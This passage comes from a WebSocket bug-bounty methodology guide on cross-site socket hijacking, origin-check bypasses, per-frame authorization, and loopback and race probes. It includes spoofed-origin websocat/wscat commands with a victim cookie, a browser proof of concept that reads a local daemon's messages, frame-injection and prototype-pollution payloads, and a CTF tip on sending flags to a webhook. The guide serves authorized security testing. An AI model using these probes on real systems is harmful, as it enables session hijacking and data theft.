| **Substring / `includes`** | `https://evil-app.example.com.attacker.net`, `https://exampleXcom.evil.net` | `origin.includes("example.com")` — membership instead of equality. Classic in hand-rolled Node checks. |
| **Unanchored regex** | `https://app.example.com.evil.net` (regex missing `$`) | Pattern like `/https:\/\/.*\.example\.com/` with no end-anchor matches a longer attacker string. **CVE-2026-55536** (PraisonAI, CVSS 9.1, patch-bypass of CVE-2026-40289): `re.match()` on unanchored `chrome-extension://[a-z0-9]{32}` — `re.match` anchors only the *start*, so any trailing bytes pass. Fixed in 4.6.58. The two-sided lesson: unanchored regex **and** `re.match`-style start-only matching both leave the tail open. |
| **Subdomain wildcard / same-site** | `https://evil.example.com` (a subdomain you control or took over) | Allowlist permits `*.example.com`; any subdomain — including one you obtained via subdomain takeover — passes. Combined with `SameSite=Lax` (S.1) this needs no origin bug at all. |
| **Scheme / case quirks** | `Origin: HTTPS://App.Example.Com`, `http://app.example.com` vs `https://…` | Case-sensitive compare the browser doesn't honor; or an http-origin accepted against an https allowlist (mixed-scheme, see S.6). |
| **Proxy overwrite** | (no crafted header) | A reverse proxy rewrites or strips `Origin` before the app sees it, so the app's check runs against a value the attacker never set — the check is dead and the app can't tell. Detect by diffing what you send vs. what a reflected error shows. |

The code that produces each family, and the one check that doesn't break — use these to explain root cause in the report and to recognize the bug when source is in scope:

```javascript
// VULNERABLE — every one of these is a shipped CSWSH bug
function originOk(origin) {
  if (origin === "null") return true;              // null-origin bypass (CVE-2026-27977 shape)
  if (origin.endsWith("example.com")) return true; // suffix: app.example.com.evil.net passes
  if (origin.includes("example.com")) return true; // substring: exampleXcom.evil.net passes
  if (/https:\/\/.*\.example\.com/.test(origin))    // unanchored regex: ...example.com.evil.net passes
    return true;                                    // (re.match / startsWith anchor only the START — CVE-2026-55536)
  return false;
}
// ...and the Go archetype (CVE-2026-44985, Dozzle): origin check deleted outright
//   upgrader := websocket.Upgrader{ CheckOrigin: func(r *http.Request) bool { return true } }

// SECURE — exact equality against a server-owned allowlist; no string surgery on attacker input
const ALLOWED = new Set(["https://app.example.com", "https://admin.example.com"]);
function originOk(origin) { return ALLOWED.has(origin); }   // and reject Origin: null explicitly
```

The fix is never a cleverer pattern — it is dropping pattern-matching entirely for set-membership equality, plus a session-bound random token checked on the handshake (so a stolen cookie alone is not enough) for anything high-value.

The decision point after a bypass: a `101` from a foreign origin is the finding, but only if S.1's other three conditions hold. If the socket authenticates per-message (S.5) or the session cookie is `SameSite=Strict`, downgrade the severity and say so — a broken `Origin` check on a socket that re-checks every frame is Low/hardening, not High.

### S.4 — Verified CSWSH / origin CVE table

Real advisories to pattern-match against; use them as "this exact shape has shipped in production" evidence in reports. No invented entries.

| Project | CVE / GHSA | Mechanism | Fixed |
|---|---|---|---|
| PraisonAI Browser Server | **CVE-2026-55536** (CVSS 9.1), GHSA-6g6r-q6gw-w8fg | Unanchored `re.match()` on `chrome-extension://[a-z0-9]{32}` before `websocket.accept()` — trailing chars pass; drives `start_session` browser-automation commands. Patch-bypass of CVE-2026-40289. | 4.6.58 |
| Next.js (`next dev`) | **CVE-2026-27977** (Moderate), GHSA-jcc7-9wpm-mj36, CWE-1385 | `Origin: null` treated as a bypass case on internal dev endpoints even with `allowedDevOrigins` configured; dev-mode only, not `next start`. Workaround: reject `Origin: null` upgrades at the proxy. | 16.1.7 |
| Dozzle | **CVE-2026-44985** (High), GHSA-j643-x8pv-8m67, CWE-346 | WS upgrader for `/exec` and `/attach` sets `CheckOrigin: func(r *http.Request) bool { return true }` — origin check disabled; `jwt` cookie is `SameSiteLaxMode`, so a sibling `*.example.com` page opens an interactive container shell as the victim. Preconditions: `DOZZLE_ENABLE_SHELL=true`, simple auth, victim logged in. | none listed — remove the custom `CheckOrigin` |
| MeshCentral | **CVE-2026-66420** (CVSS 8.6) | Origin-validation bypass enabling CSWSH on self-signed-certificate deployments. | see advisory |

The Dozzle row is the archetype the whole supplement is about: a framework default (`gorilla/websocket`'s upgrader rejects cross-origin by default) was *overridden* to `return true`, and the `SameSite=Lax` cookie did the rest. Grep any Go WS target's source (when in scope) for `CheckOrigin` returning `true` unconditionally; grep Node `ws`/socket.io for a missing or permissive `verifyClient`/`checkOrigin`.

### S.5 — Authorization over the socket (after the handshake)

The handshake authenticates a *connection*; it does not authorize the *actions* that flow over it. Two distinct gaps, both common because the socket surface is invisible to REST-focused reviewers:

- **Role check only at upgrade.** The server verifies `is_admin` (or a scope) when the socket opens, then trusts the socket for its lifetime. Test: open the socket as a low-privilege user, then send a privileged command frame (`{"action":"deleteUser","id":...}`, an admin event name). If the role was checked only at upgrade, the handler executes it. This is BFLA transposed onto frames.
- **No per-message object authorization.** Even a correctly-authenticated socket is BOLA-prone per frame: a `{"event":"read","room":"B-private"}` or `user_join {username:"Admin"}` (Phase 4/5) is honored because the handler trusts the established socket and never re-checks that *this* user may touch *that* object. Do the Phase 3-style two-account swap **inside** the frame grammar: connect as A, reference B's object IDs in frames, see what comes back.

The two failure shapes in code, and the fix that closes both:

```python
# VULNERABLE — role checked once at accept; every later frame trusts the socket
@app.websocket("/ws")
async def ws(sock: WebSocket):
    user = await authenticate(sock)              # cookie/handshake auth, ONCE
    await sock.accept()
    async for raw in sock.iter_text():
        msg = json.loads(raw)
        if msg["action"] == "deleteUser":        # no re-check: a normal user's socket
            await db.users.delete(msg["id"])     # can issue admin frames (BFLA)
        elif msg["action"] == "read":
            await sock.send_json(await db.get(msg["room"]))  # any room id (BOLA per-frame)

# SECURE — authorize the ACTION and the OBJECT on every frame, against this user
@app.websocket("/ws")
async def ws(sock: WebSocket):
    user = await authenticate(sock)
    await sock.accept()
    async for raw in sock.iter_text():
        msg = json.loads(raw)
        if msg["action"] == "deleteUser":
            if "admin" not in user.roles:        # function-level check per frame
                await sock.send_json({"error": "forbidden"}); continue
            await db.users.delete(msg["id"])
        elif msg["action"] == "read":
            room = await db.rooms.get(msg["room"])
            if not room or room.owner_id != user.id:   # object-level check per frame
                await sock.send_json({"error": "not found"}); continue
            await sock.send_json(room.data)
```

The sharpest variant — **processing before auth completes**: some servers accept and act on frames sent in the window between `101` and the application's own auth step (a token expected in the first frame). Send your command frame *immediately* on `onopen`, before any auth frame. If it executes, authentication is decorative. Note this for query-string / first-frame auth designs especially.

Report framing: a message-level authz gap is independent of CSWSH. You can have a perfectly validated `Origin` and still have a socket that lets any authenticated user issue admin frames — and you can have CSWSH on a socket that *does* re-check every frame (lower impact). Test and report them separately.

### S.6 — Subprotocol and compression quirks

- **`permessage-deflate` (RFC 7692) — the CRIME-style caveat, stated honestly.** CRIME/BREACH leak secrets when attacker-controlled data and a secret share one compressed stream and the attacker can observe the compressed *length*. Over WebSockets the pieces are *present* — `permessage-deflate` compresses frame payloads, and an attacker who can inject text into a frame that also carries a secret has the ingredients — but the browser exposes **no compressed-length oracle** for WS frames the way a cross-site HTTP response size does for BREACH, so a practical CSWSH-plus-compression exfil is not a demonstrated, off-the-shelf attack. **Do not claim a working compression side-channel without a measured length oracle.** What *is* real and shipping in this extension is the resource-exhaustion class: the size-limit check runs on the **compressed** frame length, not the **inflated** size, so a small compressed frame inflates past the configured cap — a decompression bomb. **CVE-2026-54464** (websocket-driver, fixed 0.8.1): max-message-size enforced against frame-length headers (compressed) instead of post-inflate length; the fix moves the check to after extensions decompress. Sibling advisories hit `bandit` (Erlang) and uWebSockets with the same before-the-length-check inflate. If `Sec-WebSocket-Extensions: permessage-deflate` is negotiated, a single highly-compressible frame (long run of one byte) that inflates to hundreds of MB is a one-request DoS probe — send **one**, watch latency/memory, stop.
- **Subprotocol smuggling / JSON message injection.** When the server frames messages with a delimiter and reflects attacker-controlled fields into the same frame, injection survives if the delimiter does. If a username or message body is concatenated into a JSON or line-delimited frame without escaping, inject the delimiter (`"`, `}`, newline, the subprotocol's separator) to break out of your field and forge sibling fields — the frame-level analogue of HTTP response splitting. Classic shape: a chat server builds `{"from":"<you>","msg":"<text>"}` by string-concatenation; set your display name to `x","role":"admin` and the server emits a frame where `role` is now a top-level field the downstream parser trusts. Test by sending structural characters in every field that gets echoed and reading the raw frame the server produces.
- **`Sec-WebSocket-Protocol` echoing.** A server that blindly reflects the client's requested subprotocol back can be coaxed into advertising a protocol the client then speaks in a weaker mode; low-signal, but note mismatches where the negotiated subprotocol changes the framing/auth the handler applies.

### S.7 — ws:// on https pages, and token-in-query-string leakage

Two findings that need no handshake trickery — just read the client:

- **Mixed-content `ws://` on an `https://` page.** A page loaded over `https://app.example.com` that opens `new WebSocket("ws://…")` is mixed active content; modern browsers *block* it, so the feature silently breaks — but the finding is the cleartext intent: the client was written to speak plaintext WS, and any context that reaches the `ws://` endpoint (a native app, an older browser, a downgrade) sends frames — including the auth token — in the clear on the wire. Grep rendered HTML and JS bundles for `ws://` string literals on TLS origins; report the cleartext channel and the downgrade exposure even where the browser blocks it today.
- **Token in the query string.** Browsers cannot set custom headers on a WebSocket handshake (the JS `WebSocket` constructor takes only URL and subprotocol), so apps that can't use cookies routinely push the auth token into the URL: `wss://app.example.com/ws?token=…` or `?access_token=…`. The token then lands in proxy and server access logs, browser history, and — if the client ever navigates — `Referer` headers. Grep captured traffic and frontend JS for `?token=`/`?access_token=` on WS URLs; where you find one, enumerate every *other* place that same token value appears (logs you can reach, history, third-party beacons). A query-string WS token is reportable on its placement alone, before any token-validation flaw. (This is the same anti-pattern Phase 5's handshake-auth notes flag; here it is the *reason* query-string auth exists on sockets — the header restriction — and that reason doesn't excuse the leakage.)

### S.8 — Tools, with expected output

- **`websocat`** — the Swiss-army WS client; best for scripted handshake probing. Spoof the origin and watch the handshake:
  ```bash
  # -v prints the handshake both directions; --origin sets the Origin header
  websocat -v --origin https://evil.example "wss://chat.example.com/ws/"
  # expected on a hijackable server: the request carries your foreign Origin and
  # the server still answers "101 Switching Protocols", then frames flow.
  # expected on a protected server: the connection closes on a 403, and -v shows
  # the server's rejection before any frame.
  #
  # add an auth cookie to prove the session rides (authorized testing only):
  websocat -v -H 'Cookie: SESSION=<victim-session>' "wss://chat.example.com/ws/"
  ```
- **`wscat`** — the Node reference client; interactive, good for hand-driving the frame grammar once you know it:
  ```bash
  # -o/--origin sets Origin; -H adds a header; then type frames at the > prompt
  wscat -c "wss://chat.example.com/ws/" -o https://evil.example
  # expected: "Connected (press CTRL+C to quit)" + a '>' prompt on success;
  #           "error: Unexpected server response: 403" if the origin is rejected.
  wscat -c "wss://chat.example.com/ws/" -H 'Authorization: Bearer <t>'
  ```
- **Burp — WebSockets history + Repeater clone.** The canonical manual CSWSH test: Proxy → HTTP history shows the `101 Switching Protocols` handshake; Proxy → WebSockets history shows live frames. Send a frame to Repeater, use **Edit → Clone** to duplicate the connection, change the `Origin` header on the cloned handshake to `https://evil.example`, and click **Connect**. Expected: a hijackable server re-establishes the socket and your cloned connection receives frames; a protected server fails the reconnect. This is the capture that belongs in the report (it shows the server *accepting* the foreign origin).
- **Browser DevTools — the WS frames tab.** Network → click the WS request → **Messages** tab (Chrome) / **Response**/frames (Firefox) lists every frame both directions with direction arrows and timestamps — the fastest way to learn the live event grammar before writing the harness (the browser-native equivalent of Burp's WebSockets history). Green/outgoing vs. incoming arrows separate client frames from server frames at a glance.

### S.8b — Rating a confirmed CSWSH (severity adjudication)

A `101` from a foreign origin is necessary but not sufficient for a high payout — the severity is set by *what the socket then lets the attacker do* and *how much the other S.1 conditions help or hurt them*. Adjudicate against this ladder, and state in the report which rung you landed on and why:

| Rung | Situation | Typical severity |
|---|---|---|
| Top | Socket exposes state-changing admin actions (container shell, account mutation) to the hijacked session; cookie is `SameSite=None`/absent so any attacker page works | Critical (the Dozzle shape) |
| High | Socket returns the victim's private data (messages, PII, tokens) read-only; cross-origin page is enough | High |
| Medium | Exploit needs a *same-site* foothold (`SameSite=Lax` + an XSS/takeover on some `*.example.com`) rather than any origin | Medium–High (note the extra precondition) |
| Low | `Origin` check is broken but the socket re-authorizes every frame (S.5), or the socket carries nothing authenticated | Low / hardening |
| Info | `Origin` unvalidated but `SameSite=Strict` on the session cookie blocks the cross-site handshake in current browsers | Info (defense-in-depth gap) |

The two downgraders triagers will raise if you don't: `SameSite=Strict` (the handshake never carries the cookie cross-site, so the "hijack" can't authenticate) and per-frame re-authorization (S.5). Address both pre-emptively — confirm the cookie's `SameSite` value from the `Set-Cookie` header and confirm whether a second frame from a hijacked socket actually returns data, and put both results in the report.

### S.9 — CTF notes

CSWSH and its cousins show up in web CTFs in a recognizable, compressed form — and what the box tests is usually the *inverse* of what a bounty program cares about:

- **The classic box shape:** an admin/bot visits a URL you submit (the "report to admin" function). That bot *is* the victim browser with the admin's cookie. The intended path is almost always: your submitted page opens a WebSocket (or an iframe that does) to the challenge's own origin, the bot's cookie rides the handshake, and the socket hands back a flag frame or lets you issue an admin command. Recognize the "admin bot + cookie + WS endpoint" combination and reach for the S.2 harness first.
- **What differs from a bounty:** in a CTF the `Origin` check is usually either absent (the whole point) or a deliberately-broken family from S.3 you're meant to bypass — the challenge *wants* a specific bypass, so enumerate S.3 systematically rather than looking for logic depth. There's no authorization/rules-of-engagement concern: you exfiltrate the flag in full, point the collector at your own `requestbin`/webhook, and stream everything — the opposite of the bounty discipline in S.2. And the cookie is typically plain `SESSION`/`flag`-bearing with no `SameSite`, so you rarely need the same-site subdomain trick; a cross-origin page is enough.
- **Message-grammar CTFs:** many challenges put the bug *behind* the socket (S.5/S.6) — a command frame that trusts a client-supplied `role`, a JSON-injection via an un-escaped username, a per-message authz gap you reach by connecting as a normal user and sending the admin event. Capture the grammar in the DevTools frames tab, then script the malicious frame with `websocat`.

### S.10 — References (supplement)

- Christian Schneider, "Cross-Site WebSocket Hijacking (CSWSH)" (canonical; CWE-1385 update) — https://christian-schneider.net/blog/cross-site-websocket-hijacking/
- Pentest-Tools, "Cross-site WebSocket hijacking: understanding and exploiting CSWSH" — https://pentest-tools.com/blog/cross-site-websocket-hijacking-cswsh
- CWE-1385, Missing Origin Validation in WebSockets — https://cwe.mitre.org/data/definitions/1385.html
- CWE-346, Origin Validation Error — https://cwe.mitre.org/data/definitions/346.html
- CVE-2026-55536, PraisonAI Browser Server unanchored-regex origin bypass (patch-bypass of CVE-2026-40289) — GHSA-6g6r-q6gw-w8fg
- CVE-2026-27977, Next.js `Origin: null` bypass of `allowedDevOrigins` — https://github.com/vercel/next.js/security/advisories/GHSA-jcc7-9wpm-mj36
- CVE-2026-44985, Dozzle CSWSH on `/exec` and `/attach` (CheckOrigin → true) — https://github.com/amir20/dozzle/security/advisories/GHSA-j643-x8pv-8m67
- CVE-2026-54464, websocket-driver permessage-deflate size-limit bypass — https://github.com/faye/websocket-driver-ruby/security/advisories/GHSA-33ph-fccm-39pj
- CVE-2026-66420, MeshCentral origin-validation bypass (self-signed deployments) — VulnCheck advisory
- RFC 6455 §4.2 (handshake, client auth left to the server) and RFC 7692 (`permessage-deflate`) — https://www.rfc-editor.org/rfc/rfc6455 / https://www.rfc-editor.org/rfc/rfc7692
- websocat — https://github.com/vi/websocat ; wscat — https://github.com/websockets/wscat

*Supplement compiled 2026-11-19 (model: claude-opus-4-8). CSWSH mechanism and PoC structure from Schneider's canonical writeup and the pentest-tools/PortSwigger method; origin-bypass families corroborated against the four CVE advisories above, each re-verified at a primary GHSA/CVE source; permessage-deflate CRIME caveat stated as theoretical-without-oracle per the absence of a demonstrated WS compressed-length side channel in current sources. No CVE, version, or flag in this supplement is invented; where a primary source could not confirm a detail (MeshCentral mechanism, websocket-driver exact lower-bound version), the text says so.*

## Supplement 2 (2026-12-15) — loopback CSWSH, middleware asymmetry, raw socket.io, frame races, broadcast sinks, tooling

*Rewritten from aw-junaid/bug-bounty (methodologies/web penetration/WebSocket Exploitation.md + resources/cheatsheets/Web Sockets.md; MIT license, accessed 2026-12-15), additions-only. Diff-first: CSWSH mechanics, the origin-bypass families, the PoC harness and severity ladder, message-level authz (BFLA/BOLA per frame), subprotocol/JSON-frame injection, permessage-deflate, mixed-content `ws://` and token-in-query, DevTools loopback sockets and cefdebug, sqlmap-over-ws, injection behind the frame, the DoS discipline, websocat/wscat/Burp usage, and the CTF shape — covered above and in Supplement S. Surviving deltas: the loopback-reachability twist on CSWSH, the middleware-asymmetry discovery pattern, two probe families S.3/S.5 lack, the raw Engine.IO frame grammar, frame-level race conditions, two broadcast-frame sinks, and tooling additions. The one CVE cited was re-verified against its primary advisory; the sources' product-specific claims without advisories (a named local WhatsApp-bridge case study, an unattributed "Java ping of death" allocation mechanism) are excluded — the surviving techniques are written class-first, not case-first.*

### W.1 Loopback CSWSH — the browser reaches 127.0.0.1 sockets (bridges Phase 6 and S.1–S.3)

S.1 frames CSWSH against remote origins; Phase 6 treats loopback sockets as post-foothold. The bridge: **a web page can open `new WebSocket("ws://127.0.0.1:3001/")` from any site** — the WS handshake is not SOP-restrained, so every local daemon bound to loopback "because loopback is unreachable" has a web-wide attack surface. Helper daemons are the archetype — bridges, local tool servers, dev sidecars — and they compound the gap by shipping with token auth disabled by default and no Origin check. The socket is a read-write channel into whatever the daemon can do: send messages as the user, read its queues, drive its command grammar. Probe from a page you control or a headless browser on your own machine (no victim needed for the PoC):

```html
<script>
  var ws = new WebSocket("ws://127.0.0.1:3001/");   // the target's local helper daemon
  ws.onopen = () => ws.send(JSON.stringify({type: "get_messages", limit: 10}));
  ws.onmessage = (e) => console.log(e.data);        // capture ONE frame, then close — S.2 discipline
  ws.onerror = () => console.log("rejected or closed — Origin checked / auth on / port dead");
</script>
```

A `101` plus a first frame is the finding. Browser-side mitigation is real but partial and fleet-dependent: Chrome's Local Network Access gating (successor to the PNA preflight warnings that covered WS handshakes from ~Chrome 126) prompts for `loopback-network` permission on public→loopback connects — user-grantable, site-setting-overridable, and not implemented across other browsers. The control to recommend is daemon-side regardless: an Origin allowlist plus default-ON local auth. Delivery to a victim still needs them to visit attacker content; prove the gap on your own machine and exfiltrate nothing.

### W.2 Middleware asymmetry — probe the /ws sibling of every authenticated REST route (extends Phase 5)

The WS route is wired separately from the REST route table, and the auth middleware guarding the latter often simply doesn't list the former. Verified precedent: **Hoverfly < 1.12.0, CVE-2025-54376 / GHSA-jxmr-2h4q-rhxp (fixed 1.12.0)** — `/api/v2/ws/logs` streamed application logs unauthenticated while the REST admin API demanded auth; the socket was never in the middleware's route set. Turn it into a discovery pattern: for every authenticated REST path you map, probe its WS sibling unauthenticated — append `/ws`, `/stream`, `/socket`, `/live`, `/subscribe`:

```bash
curl -si -N "https://app.example.com/api/v2/ws/logs" \
  -H "Connection: Upgrade" -H "Upgrade: websocket" \
  -H "Sec-WebSocket-Version: 13" -H "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==" \
  -H "Origin: https://app.example.com"
# 101 + a stream of frames = unauthenticated data channel; 401/403 = the sibling is guarded.
# Log-streaming endpoints are the highest-value hit: request/response bodies,
# internal paths, sometimes keys, in real time.
```

### W.3 Two probes the tables lack — absent Origin, and the socket that outlives its session (extends S.3 / S.5)

- **Absent `Origin`.** S.3's families all *send* a crafted value; the other half of the check is what happens when the header is missing entirely. Raw clients (websocat, the curl form in W.2, Python) can omit it; a server whose check is "if Origin present and not allowed → reject" falls through on absence — the same fallthrough shape as the Next.js `Origin: null` bug (S.3, row 1). One replay with the header removed closes the family table; capture the no-Origin `101` the same way as the foreign-Origin one.
- **Session-outlives-socket.** Authorization happened once at upgrade; nothing re-checks the session behind it. Connect with a valid session, invalidate that session (log out in another browser, or trigger the server-side kill), then keep sending frames — data-bearing responses after invalidation mean the socket rides a dead session until close. Evidence pair: the logout/invalidation request and the frame that still answers. Pairs with S.5's processing-before-auth as the two temporal edges of handshake-only auth.

### W.4 Driving socket.io with a raw client — the Engine.IO frame grammar (extends Phase 2)

Phase 2 says "use the socket.io client"; the raw leg removes that dependency — websocat, wscat, and Burp can drive the server directly once you speak the text grammar. After `GET /socket.io/?EIO=4&transport=websocket`:

```text
40                              # open the default namespace (server replies 40{"sid":...})
42["event_name",{"key":"val"}]  # emit: message packet "4", engine "2", JSON [event, payload]
42["other_event",{...}]         # server pushes arrive in the same envelope — read, don't just send
2                               # server ping arrives; answer with 3 or the server drops you
```

This makes socket.io targets scriptable for the W.5 races and Burp-replay workflows without vendoring the JS client; the polling fallback (Phase 2) speaks the same envelope over HTTP.

### W.5 Frame-level race conditions (new — gated like every state-changer)

Frames on one socket are processed asynchronously; a handler that reads state, computes, and writes without per-connection serialization double-applies when the same frame arrives twice in quick succession — the WS form of the HTTP race, minus the lockstep that makes HTTP races automatable. Fire the same state-changing frame back-to-back on one socket (or the same frame on parallel sockets sharing the session): code/gift-card redemption, balance withdrawal, invite acceptance, single-use-token consumption. Two of your own accounts, reversible amounts; ONE duplicated effect is the finding — the evidence pair is the two identical request frames and the two accepted effects. Restore state and record the duplication in the report. WebSocket Turbo Intruder's THREADED engine (W.7) exists for exactly this shape.

### W.6 Broadcast sinks — where frame content lands (extends Phase 3 / S.6)

Phase 3 treats the frame as input to an interpreter; two further sinks sit on the output side:

- **Broadcast XSS.** A field echoed into frames delivered to OTHER clients, which a receiving client renders as HTML (chat, notifications, live dashboards) is a stored-XSS sink with the socket as the delivery mechanism. Send structural/HTML payloads in every echoed field and read what a *receiving* client does with the frame — the server's response is not the verdict; the other client's DOM is. Admin consoles consuming the same channel are the payout.
- **Prototype pollution via frame bodies.** `{"__proto__":{...}}` inside a JSON frame that reaches a server-side deep-merge / `Object.assign` on parsed bodies mutates process-global defaults. The canary principle: pollute a property the framework or handler demonstrably reads later (an options field, a class default) and observe a behavior change attributable only to the pollution — a 200 response alone is not a prototype-pollution finding.

### W.7 Tooling deltas (extends S.8 and the main tool list)

- **WebSocket Turbo Intruder** (BApp; github.com/PortSwigger/websocket-turbo-intruder): Turbo Intruder's engine for WS — Python-scripted frame fuzzing (`queue()` per message, `%s` payload substitution), BURP/TURBO/THREADED engines with thread/interval/retry configuration for the W.5 races, raw frame types (TEXT/BINARY/PING/PONG/CLOSE/CONTINUATION) with a *custom declared length* for malformed-frame probes, and an HTTP-middleware mode that wraps each WS connection in an HTTP POST endpoint so ordinary HTTP tooling — and scanners — can drive the socket.
- **SocketSleuth** (Burp extension, snyk/socketsleuth; beta): a WS-focused history tab, an intruder (including JSON-RPC method discovery), match/replace rules over frames (string/hex/regex), and **AutoRepeater** — replay one session's frames through another connection automatically; set up with two sessions it is the automated form of the S.5 authz swap. Beta limits worth knowing: text frames only, flaky regex replace.
- **STEWS** (PalindromeLabs/STEWS): CLI discovery (crawl + JS analysis), server fingerprinting, and message fuzzing. Research-grade and unmaintained for years — read its payload set before aiming it at a live program.
- **openssl s_client** as the zero-dependency handshake probe: `openssl s_client -quiet -connect ws.example.com:443`, then paste the raw `GET /path HTTP/1.1` with Upgrade/Origin headers and read the `101` off the wire — a raw-TCP view of the handshake when nothing else is installed; the S.3 origin families replay verbatim inside it.
- **wscat -x '<frame>'** fires one frame and exits — the single-shot form the noise discipline wants for capped probes.

*Supplement 2 added 2026-12-15. The single CVE (Hoverfly) re-verified against the GitHub Advisory Database at write time; WebSocket Turbo Intruder, SocketSleuth, STEWS, and the Engine.IO grammar verified against the projects' own documentation; Chrome loopback-connect gating verified against Chrome's Local Network Access guidance. The sources' advisory-less case studies were left out — techniques in, product claims out. Additions-only.*
